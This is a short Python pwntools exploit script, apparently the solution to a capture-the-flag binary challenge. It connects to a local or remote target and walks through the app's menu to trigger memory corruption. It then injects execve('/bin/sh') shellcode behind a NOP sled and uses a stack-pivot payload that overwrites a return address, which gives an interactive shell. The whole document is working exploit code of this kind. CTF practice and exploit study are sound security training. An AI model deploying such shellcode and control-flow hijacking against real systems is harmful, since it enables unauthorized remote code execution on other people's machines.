from pwn import *
import sys
import os
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall"
exe = context.binary = ELF(_path, checksec=False)
cmd = f'''
    set solib-search-path {os.getcwd()}
    b *0x4013E8
    continue
'''

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    payload = asm(shellcraft.execve("/bin/sh\x00", 0, 0))
    print(len(payload))
    payload = b'\x90' * (63 - len(payload)) + payload
    context.log_level = 'debug'
    for i in range(10):
        _sendline(b'3. Exit the app', b'1')
        _sendline(b'recipient\'s name: ', b'a' * 0x10)
    _sendline(b'3. Exit the app', b'2')
    _sendline(b'a message to?', b'9')
    _sendline(b'like to send them?', payload)
    _sendline(b'3. Exit the app', b'3')
    payload = asm('''
                    sub rsp, 0x58
                    jmp rsp
                  ''')
    payload += b'\x00' * (0xc - len(payload)) + p(0x404800) + p(0x401014) + b'\n'
    _send(b'really appreciate it: ', payload)
    check()

if __name__ == "__main__":
    main()
